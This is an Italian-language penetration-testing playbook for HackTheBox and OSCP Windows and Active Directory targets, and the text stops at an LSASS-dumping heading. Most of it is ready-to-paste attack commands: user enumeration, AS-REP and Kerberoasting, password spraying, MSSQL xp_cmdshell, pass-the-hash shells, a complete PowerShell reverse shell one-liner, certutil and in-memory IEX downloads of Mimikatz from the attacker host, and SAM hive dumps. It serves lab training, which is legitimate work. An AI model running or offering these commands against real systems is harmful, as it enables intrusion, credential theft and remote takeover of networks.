---
aliases:
  - Windows Master Playbook
  - Active Directory Playbook
  - HTB Windows Guide
  - Windows Oracle
tags:
  - htb
  - oscp
  - windows
  - activedirectory
  - methodology
  - runbook
  - cheatsheet
  - master
type: master-playbook
os: windows
version: 2.1
---

# 🪟 Windows & Active Directory Penetration Testing — Oracolo Operativo

> [!abstract] 🗺️ Indice Operativo — Mappa della Kill Chain Windows & AD
> | Fase | Sezione | Scopo Operativo | Azione Chiave & Target | Link Rapido |
> | :---: | :--- | :--- | :--- | :---: |
> | **`0`** | **Setup Iniziale & Workspace** | Preparazione ambiente | Variabili `$IP`/`$DOMAIN`/`$DC_IP`, `/etc/hosts`, sync orario NTP | [[#0. Setup Iniziale & Workspace\|⚡ Setup]] |
> | **`1`** | **Network Recon & Nmap** | Scansione porte Windows | Pipeline TCP All-in-One 65.535 + Deep Scan, Scan Rapido, UDP mirato (53, 88, 123, 161, 389) | [[#1. Network Reconnaissance & Pipeline Nmap\|🔍 Recon]] |
> | **`2`** | **Service Triage (PentestPad)**| Matrice porte Windows/AD | Triage 20+ porte (53, 88, 135, 139/445, 389, 1433, 3389, 5985, CertSrv) | [[#2. Service Triage & Matrice Decisionale Porte Windows (PentestPad)\|🎯 Triage]] |
> | **`3`** | **Initial Access & Foothold** | Ricognizione & Exploit | SMB anonymous, .NET decompile, Kerbrute, AS-REP, LDAP dump, MSSQL Linked | [[#3. Initial Access & Foothold (Standalone & Dominio)\|🌐 Access]] |
> | **`4`** | **Shells, Accesso & NTLM** | Evil-WinRM & Impacket | Evil-WinRM (Password / Pass-the-Hash `-H`), PS reverse shells, psexec/wmiexec | [[#4. Shell Access, Interazione Remota & Pass-The-Hash\|🐚 Shells]] |
> | **`5`** | **File Transfer (Kali ↔ Win)** | Download strumenti | Certutil, PowerShell `iwr`/`DownloadFile`, SMB server Impacket | [[#5. File Transfer (Attaccante ↔ Bersaglio Windows)\|📦 Transfer]] |
> | **`6`** | **Internal Enum & Credentials** | Estrazione credenziali | `whoami /all`, Registry SAM/SYSTEM, Winlogon, DPAPI, LAPS, Mimikatz, LSASS | [[#6. Internal Enumeration & Credential Hunting\|👤 Credentials]] |
> | **`7`** | **Local PrivEsc (Standalone)** | Escalation a SYSTEM | UAC Bypass (fodhelper), SeImpersonate (Potato Suite), Unquoted Paths, MSI | [[#7. Windows Local Privilege Escalation (Livelli Sistematica)\|👑 PrivEsc]] |
> | **`8`** | **Active Directory Attacks** | Dominio & Domain Admin | BloodHound, ADCS (ESC1/ESC8), RBCD, Shadow Creds, gMSA, GPO, DCSync/NTDS | [[#8. Active Directory Domain Escalation & Domain Dominance\|🏰 AD Attacks]] |
> | **`9`** | **Pivoting & Tunneling** | Raggiungere subnet interne | Chisel Windows, Ligolo-ng agent, Netsh portproxy, SOCKS5 | [[#9. Pivoting & Port Forwarding (Windows)\|🚇 Pivoting]] |
> | **`10`**| **Flags, Persistenza & Report** | Convalida e reportistica | Cattura `user.txt`/`root.txt`, verifica SHA256, persistenza | [[#10. Flags, Persistenza & Report\|🚩 Flags]] |

---

## 🏷️ Definizione Variabili & Setup Shell

Prima di iniziare qualsiasi operazione su Windows o Active Directory, esporta le variabili d'ambiente nel terminale.

| Variabile | Descrizione | Esempio |
| :--- | :--- | :--- |
| **`$IP`** | Indirizzo IP del bersaglio (sincronizzato con `htb <IP>`) | `10.129.100.50` |
| **`$DOMAIN`** | Nome a dominio Active Directory completo | `corp.local` o `support.htb` |
| **`$DC_IP`** | Indirizzo IP del Domain Controller | `10.129.100.50` |
| **`$USER`** | Username identificato (es. utente di dominio o locale) | `support_user`, `armando` |
| **`$PASS`** | Password in chiaro identificata | `Welcome2026!` |
| **`$HASH`** | NTLM Hash per autenticazione Pass-The-Hash | `aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0` |
| **`$TUN0`** | Tuo indirizzo IP sulla VPN di HackTheBox | `10.10.14.X` |
| **`$LPORT`** | Porta locale per listener | `4444` |

```bash
# 1. Imposta l'IP bersaglio (o usa il comando automatico: htb <IP>)
export IP="10.129.X.X"

# 2. Dominio target e Domain Controller IP
export DOMAIN="target.htb"
export DC_IP="$IP"

# 3. Credenziali operative
export USER="user"
export PASS="password"
export HASH="aad3b435b51404eeaad3b435b51404ee:XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"

# 4. Auto-detect IP VPN su interfaccia tun0 e porta listener
export TUN0=$(ip -4 addr show tun0 2>/dev/null | grep -oP '(?<=inet\s)\d+(\.\d+){3}')
export LPORT=4444
```

---

## 0. Setup Iniziale & Workspace

Nei target Windows e soprattutto in Active Directory, la corretta risoluzione DNS e la sincronizzazione dell'orologio sono **requisiti obbligatori** per il corretto funzionamento dei ticket Kerberos.

```bash
# 1. Creazione struttura cartelle standard (solo scans, files, exploits)
mkdir -p {scans,files,exploits} && cd scans

# 2. Configura la risoluzione DNS locale in /etc/hosts
echo "$IP $DOMAIN dc.$DOMAIN" | sudo tee -a /etc/hosts

# 3. Sincronizzazione dell'orologio di sistema (OBBLIGATORIO PER KERBEROS!)
# Kerberos rifiuta ticket se la differenza di orologio supera i 5 minuti:
sudo rdate -n -s $IP || sudo ntpdate $IP

# 4. Test rapido di reachability ICMP
ping -c 2 $IP
```

---

## 1. Network Reconnaissance & Pipeline Nmap

Esegui la scansione per mappare tutti i servizi Windows e Active Directory, salvando tutti gli output in `scans/`.

### 1.1 Pipeline TCP All-in-One (Discovery 65.535 Porte + Deep Scan Mirato)
Scansiona tutte le 65.535 porte a velocità massima, estrae con precisione le porte **aperte** e lancia subito il deep scan mirato (`-sC -sV`):
```bash
#- nmap -p- : scansiona tutte le 65.535 porte TCP
#- --min-rate 5000 : invia almeno 5000 pacchetti al secondo (scansione veloce)
#- -Pn : salta il ping di discovery, tratta l'host come attivo (Windows spesso blocca ICMP)
#- awk ... /open/ : estrae solo i numeri delle porte aperte dall'output
#- paste -sd, - : unisce le porte in una lista separata da virgole
#- -sC : esegue gli script NSE di default
#- -sV : rileva versione e servizio su ciascuna porta
#- -oN scans/targeted.nmap : salva l'output in formato normale nel file
ports=$(command nmap -p- --min-rate 5000 -Pn $IP | awk -F'/' '/^[0-9].*open/{print $1}' | paste -sd, -) && [ -n "$ports" ] && nmap -sC -sV -p$ports -Pn -oN scans/targeted.nmap $IP
```

### 1.2 Scan TCP Rapido (Top 1000 Porte)
Scansione rapida opzionale sulle porte più comuni per un primo riscontro immediato:
```bash
#- -sC : esegue gli script NSE di default
#- -sV : rileva versione e servizio
#- -Pn : salta il ping di discovery
#- --min-rate 5000 : almeno 5000 pacchetti al secondo
#- -oN scans/initial.nmap : salva l'output in formato normale
nmap -sC -sV -Pn --min-rate 5000 -oN scans/initial.nmap $IP
```

### 1.3 Scan UDP Mirato sui Servizi Critici Windows
Scansione UDP veloce e interattiva sui servizi chiave di Dominio / AD:
```bash
#- sudo : lo scan UDP (-sU) richiede privilegi root per creare i pacchetti raw
#- -sU : scansione UDP
#- -p 53,88,123,161,389 : porte chiave AD (DNS, Kerberos, NTP, SNMP, LDAP)
#- -Pn : salta il ping di discovery
#- -oN scans/udp.nmap : salva l'output in formato normale
sudo nmap -sU -p 53,88,123,161,389 -Pn -oN scans/udp.nmap $IP
```

---

## 2. Service Triage & Matrice Decisionale Porte Windows (PentestPad)

> [!tip]- 🧭 Tabella Oracolo — Matrice Completa Porte & Servizi Windows/AD (Clicca per espandere)
> | Porta / Protocollo | Primo Comando Copia-e-Incolla | Prossima Azione / Verifica Immediata |
> | :--- | :--- | :--- |
> | **53 DNS** | `dig axfr @$IP $DOMAIN` · `adidnsdump -u $USER -p $PASS $DOMAIN` | Zone transfer o dump record ADIDNS per mappare tutti gli host del dominio |
> | **88 Kerberos** | `kerbrute userenum -d $DOMAIN --dc $IP /usr/share/seclists/Usernames/top-usernames-shortlist.txt` | Enumerazione utenti senza pre-auth, AS-REP Roasting, Kerberoasting |
> | **135 MSRPC** | `impacket-rpcdump $IP` · `rpcclient -U "" -N $IP` | Endpoint mapper, lookup SID, enum utenti/gruppi anonimi |
> | **139/445 SMB** | `netexec smb $IP -u '' -p '' --shares` · `smbclient -L //$IP -N` | Null session, guest share, download file eseguibili/config, test password spray |
> | **389/636/3268 LDAP** | `ldapsearch -x -H ldap://$IP -b "DC=target,DC=htb"` | Ricerca descrizioni utenti, LAPS, password hardcoded, bloodhound ingest |
> | **80/443 IIS / Web** | `whatweb http://$IP` · `curl -sI http://$IP/certsrv/` | Analisi IIS, test ASP/ASPX upload, endpoint CertSrv per attacchi ADCS |
> | **1433 MSSQL** | `impacket-mssqlclient $USER:$PASS@$IP -windows-auth` | Test `xp_cmdshell`, linked servers, cattura hash NetNTLM con Responder |
> | **3389 RDP** | `xfreerdp /v:$IP /u:$USER /p:$PASS /cert:ignore +clipboard` | Connessione grafica RDP, test `/restrictedAdmin` per Pass-The-Hash |
> | **5985/5986 WinRM** | `evil-winrm -i $IP -u $USER -p $PASS` · `evil-winrm -i $IP -u $USER -H $HASH` | Shell interattiva remota immediata con credenziali o NTLM Hash |
> | **49152+ RPC High** | `impacket-rpcdump $IP -port <PORT>` | Porte RPC dinamiche associate a servizi di sistema o terze parti |

---

### 2.1 Comandi di Triage Immediato per Servizi Windows Chiave

```bash
# --- SMB / SAMBA (Porta 445 / 139) ---
# 1. Verifica versione OS, nome dominio e firma SMB
#> Primo contatto: senza credenziali ottieni già nome del dominio, build OS e se il signing SMB è richiesto
#- netexec smb : modulo SMB di NetExec (ex CrackMapExec)
#- $IP : host bersaglio
#- -u '' : username vuoto (sessione nulla)
#- -p '' : password vuota
netexec smb $IP -u '' -p ''

# 2. Elenco share accessibili senza credenziali (Null/Guest Session)
#> La null session spesso passa anche quando guest è disabilitato: prova sempre entrambi i tool
#- -u '' -p '' : credenziali nulle (sessione anonima)
#- --shares : elenca le share e i permessi di lettura/scrittura
#- smbclient -L //$IP -N : seconda opinione; -L elenca le share, -N senza password
netexec smb $IP -u '' -p '' --shares
smbclient -L //$IP -N

# 3. Download ricorsivo di tutti i file da una share aperta
#> Scarica tutto in blocco una share leggibile: cerca credenziali nei file di config o backup trovati
#- -N : sessione anonima senza password
#- -c "..." : esegue i comandi indicati non interattivamente
#- prompt OFF / recurse ON / mget * : niente conferme, entra nelle sottocartelle, scarica tutto
smbclient //$IP/share -N -c "prompt OFF; recurse ON; mget *"

# --- RPC & NULL SESSION (Porta 135 / 445) ---
# Connessione rpcclient anonima per enumerare utenti e gruppi:
#> MS-RPC spesso permette enumerazione anonima anche quando SMB la nega: ricavi utenti e gruppi del dominio
#- rpcclient : client MS-RPC della suite Samba
#- -U "" : username vuoto
#- -N : nessuna password (sessione nulla)
#- -c "enumdomusers; querydominfo; enumdomgroups" : esegue questi comandi RPC (utenti, info dominio, gruppi)
rpcclient -U "" -N $IP -c "enumdomusers; querydominfo; enumdomgroups"

# Lookup dei SID per verificare alias e nomi account:
#> Conferma se un nome utente esiste davvero (es. Administrator rinominato) tramite risoluzione SID
#- -U "" -N : sessione nulla
#- -c "lookupnames ..." : risolve i nomi indicati nel loro SID (conferma se esistono)
rpcclient -U "" -N $IP -c "lookupnames Administrator; lookupnames Guest"
```

```bash
# --- KERBEROS PRE-AUTH (Porta 88) ---
# 1. Enumerazione rapida utenti validi senza password con Kerbrute
#> Senza alcuna credenziale, Kerberos ti dice se uno username esiste nel dominio: costruisci la lista utenti per i passi successivi
#- kerbrute userenum : verifica quali username esistono via Kerberos (pre-auth)
#- -d $DOMAIN : dominio Active Directory
#- --dc $IP : IP del Domain Controller da interrogare
#- <wordlist> : lista di username da provare
#- -o scans/valid_users.txt : salva gli utenti validi trovati
kerbrute userenum -d $DOMAIN --dc $IP /usr/share/seclists/Usernames/top-usernames-shortlist.txt -o scans/valid_users.txt

# 2. AS-REP Roasting (Richiesta ticket TGT per account con DONT_REQ_PREAUTH)
#> Gli utenti senza pre-auth regalano un hash craccabile senza fornire alcuna credenziale: prova sempre su una lista utenti valida
#- impacket-GetNPUsers $DOMAIN/ : cerca account senza pre-autenticazione Kerberos
#- -usersfile scans/valid_users.txt : lista di utenti da testare
#- -dc-ip $IP : IP del Domain Controller
#- -no-pass : non serve password (è il punto dell'AS-REP roast)
#- -format hashcat : formato hash pronto per hashcat
#- -o scans/asrep_hashes.txt : salva gli hash ottenuti
impacket-GetNPUsers $DOMAIN/ -usersfile scans/valid_users.txt -dc-ip $IP -no-pass -format hashcat -o scans/asrep_hashes.txt

# 3. Cracking Hashcat per hash AS-REP ($krb5asrep$23$)
#> Cracca offline l'hash AS-REP ottenuto: se la password dell'utente è debole, ottieni credenziali di dominio valide
#- hashcat : cracker di password GPU-accelerato
#- -m 18200 : modalità hash AS-REP ($krb5asrep$23$)
#- <hashfile> <wordlist> : file con gli hash e dizionario (rockyou)
#- -r best66.rule : applica regole di mutazione alle parole del dizionario
#- -O : ottimizzazione kernel (più veloce, limite lunghezza password)
hashcat -m 18200 scans/asrep_hashes.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt -r /usr/share/hashcat/rules/best66.rule -O
```

```bash
# --- LDAP ENUMERATION (Porta 389 / 636) ---
# 1. Dump delle informazioni base di Active Directory
#> Ricava il base DN del dominio, necessario per ogni query LDAP successiva
#- ldapsearch : client LDAP a riga di comando
#- -x : autenticazione semplice (qui anonima)
#- -H ldap://$IP : URL del server LDAP
#- -s base : scope della ricerca limitato all'entry base (il rootDSE)
#- namingcontexts : attributo richiesto (rivela il base DN del dominio)
ldapsearch -x -H ldap://$IP -s base namingcontexts

# 2. Ricerca di descrizioni utente contenenti credenziali (es. 'password', 'pwd', 'init')
#> Gli admin lasciano spesso password temporanee nel campo "descrizione" di un utente: controllo rapido che ripaga
#- -b "DC=target,DC=htb" : base DN da cui cercare
#- "(description=*)" : filtro LDAP (utenti con un campo descrizione valorizzato)
#- description sAMAccountName : attributi da restituire
#- | grep -E '...' : filtra l'output mostrando solo descrizione e username
ldapsearch -x -H ldap://$IP -b "DC=target,DC=htb" "(description=*)" description sAMAccountName | grep -E 'description|sAMAccountName'

# 3. Dump completo con credenziali note tramite windapsearch
#> Con credenziali valide, estrae un quadro completo del dominio (utenti, gruppi, computer) in un comando
#- windapsearch : enumeratore LDAP/AD ad alto livello
#- -d $DOMAIN -u $USER -p $PASS : dominio e credenziali valide
#- --dc $IP : Domain Controller
#- -U : enumera tutti gli utenti del dominio
#- -m : enumera i membri dei gruppi
windapsearch -d $DOMAIN -u $USER -p $PASS --dc $IP -U -m
```

---

## 3. Initial Access & Foothold (Standalone & Dominio)

### 3.1 SMB Anonymous Looting & Decompilazione .NET (`ilspycmd` / `dnSpy`)
Spesso le share SMB anonime contengono binari interni `.exe`, file di configurazione o script:

```bash
# 1. Ispeziona e scarica file eseguibili dalla share
#> I binari interni nelle share anonime nascondono spesso credenziali o logica da reversare: scaricali
#- smbclient //$IP/support -N : connessione anonima (-N) alla share 'support'
#- -c "get UserInfo.exe files/UserInfo.exe" : scarica il file remoto nel percorso locale indicato
smbclient //$IP/support -N -c "get UserInfo.exe files/UserInfo.exe"

# 2. Decompilazione del binario .NET da riga di comando Linux con ilspycmd
#> Trasforma l'eseguibile .NET in C# leggibile: da lì leggi password hardcoded, chiavi XOR e connessioni
#- ilspycmd : decompilatore .NET (ILSpy) da riga di comando
#- files/UserInfo.exe : assembly .NET da decompilare
#- > files/UserInfo_decompiled.cs : reindirizza il C# prodotto in un file
ilspycmd files/UserInfo.exe > files/UserInfo_decompiled.cs

# 3. Cerca chiavi di cifratura, algoritmi XOR, credenziali hardcoded o query LDAP
#> Scorri il codice decompilato a caccia di segreti: password, stringhe di connessione LDAP, chiavi
#- grep -r : ricerca ricorsiva nei file
#- -n : mostra il numero di riga
#- -w : parola intera
#- -i : case-insensitive
grep -rnwi "password" files/UserInfo_decompiled.cs
grep -rnwi "ldap" files/UserInfo_decompiled.cs
```

> [!example]- 💡 Memo Reale HTB: Support (.NET Decompile, XOR Key & LDAP Query)
> In *Support*, la share SMB anonima `support` conteneva il binario `UserInfo.exe`. Decompilando con `ilspycmd`, è stata trovata una funzione che decifrava la password LDAP dell'utente `armando` tramite un semplice XOR con chiave stringa `"armando"`. Con le credenziali recuperate è stato possibile autenticarsi via LDAP e accedere al sistema tramite Evil-WinRM.

---

### 3.2 Kerberoasting (Ticket TGS con SPN)
Se possiedi credenziali di un utente qualsiasi di dominio, richiedi i ticket TGS per gli account di servizio:
```bash
# 1. Estrazione degli hash TGS Kerberoastable
#> Con un qualunque utente di dominio richiedi i ticket degli account di servizio: ne esci con hash craccabili offline
#- impacket-GetUserSPNs $DOMAIN/$USER:$PASS : cerca gli account con SPN (account di servizio)
#- -dc-ip $IP : IP del Domain Controller
#- -request : richiede effettivamente i ticket TGS (non solo la lista)
#- -format hashcat : formato hash pronto per hashcat
#- -o scans/tgs_hashes.txt : salva gli hash ottenuti
impacket-GetUserSPNs $DOMAIN/$USER:$PASS -dc-ip $IP -request -format hashcat -o scans/tgs_hashes.txt

# 2. Cracking Hashcat per hash TGS ($krb5tgs$23$)
#> Gli account di servizio usano spesso password deboli: craccale offline (silenzioso, nessun traffico verso il DC)
#- -m 13100 : modalità hash TGS Kerberoast ($krb5tgs$23$)
#- <hashfile> <wordlist> : file hash e dizionario
#- -r best66.rule : regole di mutazione
#- -O : ottimizzazione kernel (più veloce)
hashcat -m 13100 scans/tgs_hashes.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt -r /usr/share/hashcat/rules/best66.rule -O
```

---

### 3.3 Password Spraying su Dominio
Verifica una singola password su tutti gli utenti individuati (evita il lockout policy mantenendo intervalli):
```bash
# Spraying sicuro via SMB
#> Una sola password comune su tutti gli utenti validi: trova il riuso senza scattare i lockout del brute force
#- netexec smb $IP : modulo SMB di NetExec sul bersaglio
#- -u scans/valid_users.txt : file con la lista utenti (una sola password → no lockout)
#- -p 'Welcome2026!' : la singola password da spruzzare
#- --continue-on-success : non si ferma al primo successo, prova tutti gli utenti
netexec smb $IP -u scans/valid_users.txt -p 'Welcome2026!' --continue-on-success

# Spraying via WinRM
#> Stesso spraying ma verifica l'accesso WinRM: un [+] qui significa shell evil-winrm diretta
#- netexec winrm $IP : stesso spraying ma sul servizio WinRM (porta 5985)
#- -u/-p/--continue-on-success : come sopra; un [+] = accesso WinRM diretto
netexec winrm $IP -u scans/valid_users.txt -p 'Welcome2026!' --continue-on-success
```

---

### 3.4 MS-SQL Exploitation, Linked Servers & RCE (`xp_cmdshell`)

```bash
# 1. Connessione al database MSSQL
#> Entra nell'istanza MSSQL con le credenziali trovate; -windows-auth per login di dominio invece che SQL
#- impacket-mssqlclient $USER:$PASS@$IP : client MSSQL, credenziali@host
#- -windows-auth : usa l'autenticazione Windows/di dominio invece del login SQL nativo
impacket-mssqlclient $USER:$PASS@$IP -windows-auth

# 2. Abilitazione ed esecuzione comandi di sistema in xp_cmdshell:
#> Riattiva xp_cmdshell per eseguire comandi OS dal DB: spesso il servizio SQL gira come account privilegiato → RCE
SQL> enable_xp_cmdshell
SQL> xp_cmdshell whoami
SQL> xp_cmdshell powershell -enc <BASE64_PAYLOAD>

# 3. Cattura hash NetNTLM tramite cattura SMB con Responder:
#> Se xp_cmdshell è bloccato: forza il server SQL ad autenticarsi verso di te e catturane l'hash NetNTLM
# Su Kali: sudo responder -I tun0 -dw
# Su MSSQL: SQL> xp_dirtree '\\10.10.14.X\share'
```

#### 3.4.1 MS-SQL Linked Servers & Cross-Database Execution
Se il database SQL corrente ha server remoti collegati (*Linked Servers*), puoi eseguire comandi con i privilegi dell'istanza remota (spesso `sa` / `sysadmin`):

```bash
# 1. Mappatura automatica dei Linked Servers con NetExec:
#> Scopre i server SQL collegati: un link che gira come sysadmin apre RCE sull'altra istanza, spesso più privilegiata
#- netexec mssql $IP : modulo MSSQL di NetExec
#- -u $USER -p $PASS : credenziali valide
#- -M enum_links : modulo che enumera i linked server SQL configurati
netexec mssql $IP -u $USER -p $PASS -M enum_links

# 2. Query manuale all'interno di impacket-mssqlclient:
#> Elenca a mano i linked server se il modulo automatico non li mostra tutti
SQL> SELECT srvname, isremote FROM master..sysservers;

# 3. Esecuzione comandi attraverso il link (OpenQuery o EXEC AT):
#> Esegui comandi sull'istanza remota tramite il link, riattivando xp_cmdshell a cascata: pivot tra database
SQL> EXEC ('sp_configure ''show advanced options'', 1; RECONFIGURE;') AT [LINKED_SERVER];
SQL> EXEC ('sp_configure ''xp_cmdshell'', 1; RECONFIGURE;') AT [LINKED_SERVER];
SQL> EXEC ('xp_cmdshell ''whoami''') AT [LINKED_SERVER];
```

---

## 4. Shell Access, Interazione Remota & Pass-The-Hash

### 4.1 Evil-WinRM (La Shell Interattiva Primaria su Windows)
```bash
# 1. Accesso con Password in chiaro
#> La shell interattiva primaria su Windows: funziona se l'utente è nel gruppo "Remote Management Users"
#- evil-winrm : shell interattiva su WinRM (porta 5985/5986)
#- -i $IP : IP del bersaglio
#- -u $USER : username
#- -p $PASS : password in chiaro
evil-winrm -i $IP -u $USER -p $PASS

# 2. Accesso con Pass-The-Hash (NTLM Hash completo o solo parte NT)
#> Stesso accesso usando l'hash NTLM al posto della password: non serve craccare, l'hash basta per loggarsi
#- -H $HASH : hash NTLM al posto della password (Pass-the-Hash)
evil-winrm -i $IP -u $USER -H $HASH

# 3. Accesso specificando directory locale di script PowerShell (caricamento in memoria)
#> Monta una cartella di script PS nella sessione per caricarli in RAM (es. winPEAS/Mimikatz) evitando il disco
#- -s /opt/privesc_scripts/ : cartella di script PS da caricare in memoria nella sessione
evil-winrm -i $IP -u $USER -p $PASS -s /opt/privesc_scripts/
# All'interno della sessione puoi lanciare direttamente: Invoke-Mimikatz.ps1 o winPEAS.ps1
```

### 4.2 Impacket Remote Execution Suite
```bash
# --- PsExec (Crea servizio temporaneo come SYSTEM) ---
#> Shell SYSTEM immediata creando un servizio: rumoroso (lo vede l'AV) ma potente, funziona anche con hash
#- impacket-psexec $DOMAIN/$USER:$PASS@$IP : esecuzione come SYSTEM, formato dominio/utente:pass@host
#- -hashes :$HASH : Pass-the-Hash (solo parte NT, LM vuoto prima dei due punti)
impacket-psexec $DOMAIN/$USER:$PASS@$IP
impacket-psexec -hashes :$HASH $DOMAIN/$USER@$IP

# --- WMIExec (Esecuzione semi-interattiva stealth via WMI) ---
#> Più furtivo di psexec: esegue comandi via WMI senza creare servizi né toccare il disco
#- impacket-wmiexec ...@$IP : esecuzione comandi via WMI (nessun servizio creato)
#- -hashes :$HASH : Pass-the-Hash (solo NT hash)
impacket-wmiexec $DOMAIN/$USER:$PASS@$IP
impacket-wmiexec -hashes :$HASH $DOMAIN/$USER@$IP

# --- SMBExec (Esecuzione via Named Pipes SMB) ---
#> Alternativa via named pipe SMB quando psexec/wmiexec sono bloccati o monitorati
#- impacket-smbexec ...@$IP : esecuzione via named pipe SMB (stesso formato credenziali)
impacket-smbexec $DOMAIN/$USER:$PASS@$IP
```

### 4.3 PowerShell Reverse Shells & Base64 Wrapping
```bash
# 1. Genera payload Reverse Shell PowerShell:
#> Lo snippet PowerShell classico di reverse shell: apre una connessione TCP al tuo listener e dà una shell
# $client = New-Object System.Net.Sockets.TCPClient('$TUN0',$LPORT);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()

# 2. Esecuzione del payload Base64 UTF-16LE:
#> Windows accetta payload codificati con -enc (base64 UTF-16LE): comodo per eludere virgolette e filtri sulla riga di comando
#- powershell : interprete PowerShell
#- -nop : NoProfile, non carica il profilo utente (più veloce e silenzioso)
#- -w hidden : WindowStyle Hidden, nessuna finestra visibile
#- -enc <BASE64> : esegue il comando codificato in base64 UTF-16LE
powershell -nop -w hidden -enc <BASE64_UTF16_STRING>
```

---

## 5. File Transfer (Attaccante ↔ Bersaglio Windows)

### 5.1 Certutil & PowerShell WebClient
```powershell
# 1. Certutil (Built-in su tutte le versioni Windows):
#> Living-off-the-land: scarica tool dal tuo server HTTP usando un binario già presente in Windows
#- certutil : utility certificati di Windows, abusata per scaricare file
#- -urlcache : opera sulla cache URL (permette il download da una URL)
#- -f : forza (sovrascrive / ignora la cache)
#- -split : salva il contenuto scaricato su file
#- http://$TUN0/... winPEASany.exe : URL sorgente e nome file di destinazione
certutil -urlcache -f -split http://$TUN0/winPEASany.exe winPEASany.exe

# 2. PowerShell Invoke-WebRequest / DownloadFile:
#> Download via PowerShell: iwr è il più semplice, WebClient funziona anche sulle versioni PS più vecchie
#- iwr (Invoke-WebRequest) : scarica una risorsa HTTP
#- -uri http://$TUN0/... : URL sorgente
#- -OutFile winPEAS.exe : nome del file salvato localmente
#- WebClient.DownloadFile(url, dest) : alternativa .NET, funziona anche su PowerShell vecchi
iwr -uri http://$TUN0/winPEASany.exe -OutFile winPEAS.exe
(New-Object System.Net.WebClient).DownloadFile('http://' + $TUN0 + '/nc.exe', 'nc.exe')

# 3. Esecuzione diretta in memoria (Senza salvare il file su disco):
#> Esegue lo script direttamente in RAM senza scriverlo su disco: evita che l'antivirus scansioni il file
IEX(New-Object Net.WebClient).DownloadString('http://' + $TUN0 + '/Invoke-Mimikatz.ps1')
```

### 5.2 SMB Server su Kali (Condivisione Diretta)
```bash
# 1. Sulla tua macchina Kali (avvia server SMB con supporto SMB2):
#> Monta una share SMB dalla tua Kali: trasferimento comodo quando HTTP è filtrato o vuoi eseguire via UNC
#- impacket-smbserver : avvia un server SMB sulla tua Kali
#- share : nome della share esposta
#- files/ : cartella locale servita come share
#- -smb2support : abilita SMB2/3 (necessario per i Windows moderni)
impacket-smbserver share files/ -smb2support

# 2. Sul Target Windows: esegui direttamente o copia il file:
#> Dal target richiami i file direttamente dalla tua share via percorso UNC, senza nemmeno copiarli su disco
\\$TUN0\share\winPEASany.exe
copy \\$TUN0\share\nc.exe C:\Windows\Temp\nc.exe
```

---

## 6. Internal Enumeration & Credential Hunting

### 6.1 Identificazione Privilegi & Contesto Utente
```powershell
# Informazioni sull'account corrente e privilegi abilitati
#> Il primo comando dopo il foothold: cerca privilegi pericolosi (SeImpersonate, SeBackup) e gruppi dell'utente
#- whoami /all : mostra SID, gruppi e tutti i privilegi del token corrente
#- whoami /priv : mostra solo l'elenco dei privilegi (abilitati/disabilitati)
whoami /all
whoami /priv

# Informazioni sul sistema, architettura e hotfix installati
#> Versione esatta e patch installate: l'assenza di certi hotfix abilita exploit kernel noti (es. potato/printnightmare)
#- systeminfo : stampa versione OS, build, architettura e lista degli hotfix (KB) installati
systeminfo

# Utenti e gruppi locali
#> Chi sono gli admin locali e gli altri utenti: capisci chi è privilegiato e quali account bersagliare
#- net user : elenca gli account utente locali
#- net localgroup administrators : elenca i membri del gruppo Administrators locale
net user
net localgroup administrators

# Connessioni di rete e porte in ascolto locale
#> Porte in ascolto solo su localhost = servizi interni non esposti: candidati per il port forwarding
#- netstat -a : mostra tutte le connessioni e porte in ascolto
#- -n : indirizzi e porte in formato numerico (no risoluzione DNS)
#- -o : mostra il PID del processo proprietario di ogni connessione
#- findstr LISTENING : filtra solo le porte in stato di ascolto
netstat -ano | findstr LISTENING
```

### 6.2 Caccia alle Credenziali nel Filesystem & Registry
```powershell
# 1. Credenziali salvate in Winlogon (Autologon nel Registro)
#> L'autologon memorizza utente e password in chiaro nel registro: loot facile e sorprendentemente frequente
#- reg query "...\Winlogon" : legge la chiave di registro dell'autologon
#- findstr /i "Default..." : filtra (case-insensitive) i valori con utente, password e dominio di default
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" | findstr /i "DefaultUserName DefaultPassword DefaultDomainName"

# 2. Ricerca password in chiaro nei file di configurazione
#> Cerca "password" nei file di config (web.config, .xml, .ini): gli sviluppatori ce le lasciano spesso
#- findstr /s : ricerca ricorsiva nelle sottocartelle
#- /i : ignora maiuscole/minuscole
#- password : stringa cercata; poi i pattern dei file e le cartelle da scandire
findstr /si password *.xml *.ini *.txt *.config C:\inetpub\ C:\Users\

# 3. Cronologia PowerShell dell'utente (spesso contiene comandi con credenziali)
#> La history di PowerShell registra ogni comando digitato: a volte include password passate in chiaro
#- (Get-PSReadLineOption).HistorySavePath : restituisce il percorso del file di history
#- Get-Content ...ConsoleHost_history.txt : legge la history salvata su disco
type (Get-PSReadLineOption).HistorySavePath
Get-Content C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# 4. Credenziali non presidiate (Unattend.xml)
#> I file di installazione automatica contengono la password dell'admin locale (in base64): decodificala
#- type <file> : stampa il contenuto del file di risposta di installazione
#- 2>$null : sopprime l'errore se il file non esiste
type C:\Windows\Panther\Unattend.xml 2>$null
type C:\Windows\Panther\Unattended.xml 2>$null

# 5. Dump dei file SAM e SYSTEM dal Registry per estrarre gli hash NTLM locali:
#> Esporta gli hive del registro per estrarre offline gli hash NTLM locali (admin locale → Pass-the-Hash)
#- reg save hklm\sam : salva l'hive SAM (contiene gli hash NTLM degli account locali)
#- reg save hklm\system : salva l'hive SYSTEM (contiene la boot key per decifrare la SAM)
reg save hklm\sam C:\Temp\sam.save
reg save hklm\system C:\Temp\system.save
# Poi su Kali estrai gli hash con: impacket-secretsdump -sam sam.save -system system.save LOCAL
```

### 6.3 Dump delle Credenziali LSASS in Memoria
```powershell
# Dump di lsass.exe con procdump (senza far scattare Defender):
